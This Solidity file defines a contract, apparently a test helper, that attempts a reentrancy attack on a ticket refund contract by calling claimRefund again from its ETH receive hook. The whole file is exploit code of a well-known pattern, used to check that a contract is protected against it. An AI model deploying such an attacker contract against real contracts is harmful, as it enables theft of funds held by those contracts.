// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.24;

import {IERC721Receiver} from "@openzeppelin/contracts/token/ERC721/IERC721Receiver.sol";

interface ITicketRefund {
    function buyTicket(uint256 eventId) external payable returns (uint256);
    function claimRefund(uint256 ticketId) external;
}

// tries to re-enter claimRefund from the eth receive hook
contract ReentrancyAttacker is IERC721Receiver {
    ITicketRefund public immutable ticketContract;
    uint256 public ticketId;
    bool private _entered;

    constructor(address ticketAddress) {
        ticketContract = ITicketRefund(ticketAddress);
    }

    function buy(uint256 eventId) external payable {
        ticketContract.buyTicket{value: msg.value}(eventId);
    }

    function attack(uint256 id) external {
        ticketId = id;
        ticketContract.claimRefund(id);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return IERC721Receiver.onERC721Received.selector;
    }

    receive() external payable {
        if (!_entered) {
            _entered = true;
            ticketContract.claimRefund(ticketId);
        }
    }
}